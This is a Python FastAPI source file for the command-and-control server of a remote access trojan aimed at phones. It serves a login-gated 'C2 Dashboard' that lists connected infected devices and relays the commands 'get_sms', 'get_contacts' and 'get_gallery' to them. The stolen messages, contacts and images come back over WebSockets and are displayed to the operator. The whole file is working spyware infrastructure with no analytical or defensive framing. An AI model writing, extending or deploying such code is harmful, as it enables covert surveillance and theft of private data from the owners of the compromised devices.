import json
import uvicorn
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse
from pydantic import BaseModel

app = FastAPI()

# ⚠️ YOUR LOGIN
USERNAME = "admin"
PASSWORD = "SuperSecretPassword123"

active_rats = {}
active_panels = set()

HTML_PANEL = """
<!DOCTYPE html>
<html>
<head>
    <title>C2 Dashboard</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        :root {
            --bg: #0a0a0c;
            --panel: #121217;
            --border: #2a2a35;
            --text: #e0e0e0;
            --accent: #00ff41;
            --danger: #ff3333;
        }
        body { 
            background-color: var(--bg); 
            color: var(--text); 
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; 
            margin: 0; padding: 20px; 
        }
        h2, h3 { color: var(--accent); font-weight: 400; letter-spacing: 1px; }
        #login { 
            max-width: 300px; margin: 100px auto; background: var(--panel); 
            padding: 30px; border-radius: 8px; border: 1px solid var(--border); 
            box-shadow: 0 10px 30px rgba(0,0,0,0.5);
        }
        input { 
            width: 100%; padding: 12px; margin: 10px 0; background: #000; 
            border: 1px solid var(--border); color: var(--accent); 
            border-radius: 4px; box-sizing: border-box; font-family: monospace;
        }
        input:focus { outline: none; border-color: var(--accent); box-shadow: 0 0 8px rgba(0,255,65,0.2); }
        button { 
            width: 100%; padding: 12px; background: transparent; color: var(--accent); 
            border: 1px solid var(--accent); border-radius: 4px; cursor: pointer; 
            font-weight: bold; text-transform: uppercase; transition: 0.2s;
        }
        button:hover { background: var(--accent); color: #000; box-shadow: 0 0 15px var(--accent); }
        
        #dashboard { display: none; max-width: 1000px; margin: 0 auto; }
        .grid { display: grid; grid-template-columns: 1fr; gap: 20px; }
        @media(min-width: 768px) { .grid { grid-template-columns: 300px 1fr; } }
        
        .device-card { 
            background: var(--panel); border: 1px solid var(--border); 
            border-radius: 8px; padding: 20px; margin-bottom: 15px;
        }
        .device-header { display: flex; align-items: center; margin-bottom: 15px; }
        .dot { height: 12px; width: 12px; border-radius: 50%; margin-right: 10px; }
        .green { background-color: var(--accent); box-shadow: 0 0 10px var(--accent); }
        .red { background-color: var(--danger); box-shadow: 0 0 10px var(--danger); }
        
        .btn-group { display: flex; flex-direction: column; gap: 10px; }
        .btn-group button { width: 100%; padding: 8px; font-size: 12px; }
        
        #output-box { 
            background: #000; border: 1px solid var(--border); border-radius: 8px; 
            padding: 20px; font-family: 'Courier New', Courier, monospace; 
            font-size: 14px; color: var(--accent); white-space: pre-wrap; 
            min-height: 400px; overflow-y: auto; box-shadow: inset 0 0 20px rgba(0,0,0,0.8);
        }
        .output-header { display: flex; justify-content: space-between; margin-bottom: 10px; }
        .clear-btn { width: auto; padding: 5px 15px; font-size: 12px; border-color: var(--danger); color: var(--danger); }
        .clear-btn:hover { background: var(--danger); color: #fff; box-shadow: 0 0 15px var(--danger); }
        
        #image-display { max-width: 100%; border-radius: 4px; margin-top: 15px; display: none; border: 1px solid var(--border); }
    </style>
</head>
<body>
    <div id="login">
        <h2 style="text-align:center; margin-top:0;">C2 ACCESS</h2>
        <input type="text" id="user" placeholder="Username">
        <input type="password" id="pass" placeholder="Password">
        <button onclick="doLogin()">Initialize Connection</button>
    </div>

    <div id="dashboard">
        <h2>Command & Control</h2>
        <div class="grid">
            <div>
                <h3>Active Nodes</h3>
                <div id="devices"></div>
            </div>
            <div>
                <div class="output-header">
                    <h3>Terminal Output</h3>
                    <button class="clear-btn" onclick="clearOutput()">Clear</button>
                </div>
                <div id="output-box">Waiting for data...</div>
                <img id="image-display" src="">
            </div>
        </div>
    </div>

    <script>
        let ws;
        let currentDeviceId = null;

        function doLogin() {
            let u = document.getElementById('user').value;
            let p = document.getElementById('pass').value;
            
            fetch('/api/login', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({username: u, password: p})
            }).then(res => {
                if(res.ok) {
                    document.getElementById('login').style.display = 'none';
                    document.getElementById('dashboard').style.display = 'block';
                    connectWS();
                } else {
                    alert("Access Denied");
                }
            });
        }

        function connectWS() {
            let proto = window.location.protocol === 'https:' ? 'wss://' : 'ws://';
            ws = new WebSocket(proto + window.location.host + "/ws/panel");
            
            ws.onmessage = function(e) {
                let msg = JSON.parse(e.data);
                if(msg.type === "device_list") {
                    renderDevices(msg.devices);
                } else if (msg.type === "output") {
                    let box = document.getElementById('output-box');
                    box.innerText = msg.data;
                    document.getElementById('image-display').style.display = 'none';
                } else if (msg.type === "gallery") {
                    let box = document.getElementById('output-box');
                    box.innerText = "[+] IMAGE RECEIVED";
                    let img = document.getElementById('image-display');
                    img.src = "data:image/jpeg;base64," + msg.image;
                    img.style.display = 'block';
                }
            };
        }

        function renderDevices(devices) {
            let container = document.getElementById('devices');
            container.innerHTML = "";
            devices.forEach(dev => {
                let div = document.createElement('div');
                div.className = 'device-card';
                div.innerHTML = `
                    <div class="device-header">
                        <span class="dot ${dev.online ? 'green' : 'red'}"></span> 
                        <b>ID: ${dev.id}</b>
                    </div>
                    <div class="btn-group">
                        <button onclick="sendCmd('${dev.id}', 'get_sms')">📱 Get SMS</button>
                        <button onclick="sendCmd('${dev.id}', 'get_contacts')">👤 Get Contacts</button>
                        <button onclick="sendCmd('${dev.id}', 'get_gallery')">🖼️ Get Gallery</button>
                    </div>
                `;
                container.appendChild(div);
            });
        }

        function sendCmd(deviceId, action) {
            let box = document.getElementById('output-box');
            box.innerText = "[*] Requesting " + action + " from " + deviceId + "...";
            document.getElementById('image-display').style.display = 'none';
            
            if(ws && ws.readyState === WebSocket.OPEN) {
                ws.send(JSON.stringify({type: "command", target: deviceId, action: action}));
            }
        }

        function clearOutput() {
            document.getElementById('output-box').innerText = "Waiting for data...";
            document.getElementById('image-display').style.display = 'none';
        }
    </script>
</body>
</html>
"""

class LoginReq(BaseModel):
    username: str
    password: str

@app.post("/api/login")
async def login(req: LoginReq):
    if req.username == USERNAME and req.password == PASSWORD:
        return JSONResponse(content={"status": "ok"})
    return JSONResponse(status_code=401, content={"error": "Invalid credentials"})

@app.get("/")
async def get_panel():
    return HTMLResponse(HTML_PANEL)

@app.websocket("/ws/{client_type}")
async def handle_ws(websocket: WebSocket, client_type: str):
    await websocket.accept()
    
    if client_type == "panel":
        active_panels.add(websocket)
        await send_device_list(websocket)
        try:
            while True:
                data = json.loads(await websocket.receive_text())
                if data.get("type") == "command":
                    target = data.get("target")
                    if target in active_rats:
                        await active_rats[target].send_text(json.dumps({"action": data.get("action")}))
        except WebSocketDisconnect:
            active_panels.remove(websocket)
    else:
        device_id = client_type
        active_rats[device_id] = websocket
        await broadcast_device_list()
        try:
            while True:
                msg = await websocket.receive_text()
                for panel in active_panels:
                    await panel.send_text(msg)
        except WebSocketDisconnect:
            del active_rats[device_id]
            await broadcast_device_list()

async def send_device_list(panel_ws: WebSocket):
    devices = [{"id": dev_id, "online": True} for dev_id in active_rats.keys()]
    await panel_ws.send_text(json.dumps({"type": "device_list", "devices": devices}))

async def broadcast_device_list():
    for panel in active_panels:
        await send_device_list(panel)

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=10000)